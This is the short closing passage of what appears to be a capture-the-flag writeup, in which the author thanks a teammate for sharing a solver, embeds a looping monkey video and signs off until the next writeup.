I was stuck, and thanks to my teammate @jason for sharing the solver, it helped me get unstuck, upsolve the challenge, and write a solid writeup from there.

<div style="text-align: center;">
  <video src="https://media.tenor.com/VSDIGRkHoeQAAAPo/monkey-monkey-bike.mp4" width="200" autoplay loop muted playsinline></video>
</div>

see you on the next writeup.
